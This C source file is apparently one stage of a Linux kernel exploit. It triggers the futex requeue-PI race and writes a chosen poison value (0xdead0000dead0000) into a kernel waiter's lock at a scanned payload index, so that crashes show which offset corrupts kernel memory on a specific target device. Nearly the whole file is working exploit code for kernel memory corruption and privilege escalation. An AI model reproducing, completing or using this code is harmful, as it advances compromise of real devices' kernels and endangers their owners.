/* Measure, don't derive.
 *
 * The stack-frame arithmetic has been getting cross-checked against itself.
 * This instead sweeps the payload index where we place the poison and reads
 * the resulting crash address out of dmesg-equivalent behaviour: if the index
 * is right, the kernel faults at 0xdead0000dead0000.
 *
 * Because a wrong index panics the box, each candidate runs in its own boot;
 * the driver script loops over indices and greps the fault address.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

#include "stamp.h"
#include "target_hma_al00.h"

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif
#ifndef SYS_sched_setattr
#define SYS_sched_setattr 274
#endif

struct sched_attr_local {
    uint32_t size, sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_stamped, g_release;
static int g_fd;
static unsigned g_lock_index;
static uint64_t g_lockval;

/* Write the poison at an explicit payload index, bypassing stamp_build(). */
static void stamp_raw(uint8_t *p, unsigned idx, uint64_t val)
{
    memset(p, 0, CAR_MCAST_LEN_SAFE);
    *(uint32_t *)(p + 0) = 0;
    *(uint16_t *)(p + 4) = AF_INET;
    *(uint32_t *)(p + 132) = 0;
    *(uint32_t *)(p + 136) = 0;
    if (idx + 8 <= CAR_MCAST_LEN_SAFE)
        *(uint64_t *)(p + idx) = val;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    uint8_t payload[CAR_MCAST_LEN_SAFE];
    stamp_raw(payload, g_lock_index, g_lockval);
    stamp_fire(g_fd, payload);
    g_stamped = 1;
    while (!g_release)
        sched_yield();
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2) {
        printf("usage: stamp_scan <lock_payload_index_hex>\n");
        return 2;
    }
    g_lock_index = (unsigned)strtoul(argv[1], NULL, 0);
    g_lockval = 0xdead0000dead0000ULL;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    g_fd = stamp_open();
    printf("[ss] scanning lock index %#x\n", g_lock_index);

    pthread_t T, o;
    pthread_create(&T, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);

    for (int i = 0; i < 400 && !g_stamped; i++)
        usleep(5000);

    struct sched_attr_local a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a;
    a.sched_policy = SCHED_NORMAL;
    a.sched_nice = 19;
    syscall(SYS_sched_setattr, g_tid, &a, 0);

    printf("[ss] index %#x -> NO CRASH (poison did not reach waiter->lock)\n",
           g_lock_index);
    fflush(stdout);
    g_release = 1;
    return 0;
}
